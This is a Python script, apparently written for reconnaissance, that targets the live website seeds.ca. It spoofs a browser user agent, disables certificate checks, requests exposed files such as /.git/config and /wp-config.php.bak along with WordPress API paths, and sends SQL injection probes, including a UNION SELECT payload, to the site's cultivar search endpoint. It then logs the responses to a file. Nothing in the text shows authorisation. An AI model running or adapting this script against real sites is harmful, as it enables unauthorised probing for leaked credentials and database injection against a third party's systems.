import json, sys, urllib.parse
import requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "F"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"text/html,application/json,*/*;q=0.8","Accept-Language":"en-CA,en;q=0.9"})
B="https://seeds.ca"
def log(*a): print(*a,flush=True)
F=[("/.git/config",5000),("/.git/config?x=1",3000),("/.git/HEAD",2000),("/_config/",3000),("/seeds_def1.php",3000),("/_config/seeds_def1.php",4000),("/seedsx/",3000),("/wcore/",3000),("/wp-json/wp-toolkit/api",8000),("/wp-json/wp-abilities/v1",8000),("/1/wp-content/uploads/2025/07/",3000),("/wp-config.php.bak",5000)]
G=[("POST","/app/q/index.php",{"qcmd":"srcCultivars","sSrch":"tomato","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"srcCultivars","sSrch":"tomato'","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"srcCultivars","sSrch":"tomato\\","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"pcvSearch","srch":"tomato","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"pcvSearch","srch":"tomato'","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"pcvSearch","srch":"tomato' UNION SELECT 1,2,3-- -","qfmt":"json"}),
   ("POST","/app/q/index.php",{"qcmd":"srcSources","kPcv":"5","qfmt":"json"}),
   ("GET","/app/q/index.php?qcmd=pcvSearch&srch=tomato&qfmt=json",None)]
items=F if sl=="F" else G
out={"slice":sl,"res":{}}
for it in items:
    if len(it)==2: meth,p,data="GET",it[0],None
    else: meth,p,data=it
    url=B+p
    try:
        r=S.post(url,data=data,timeout=30,verify=False) if meth=="POST" else S.get(url,timeout=30,verify=False)
    except Exception as e:
        out["res"][p+str(data)]={"err":str(e)[:100]}; log("ERR",p,str(e)[:90]); continue
    b=r.text
    rec={"s":r.status_code,"len":len(b),"body":b[:8000]}
    out["res"][meth+" "+p+" "+str(data)]=rec
    log(meth,p,rec["s"],rec["len"],"|",b[:200].replace("\n"," "))
json.dump(out,open("seeds4_out_%s.json"%sl,"w"),indent=1); log("DONE",sl)
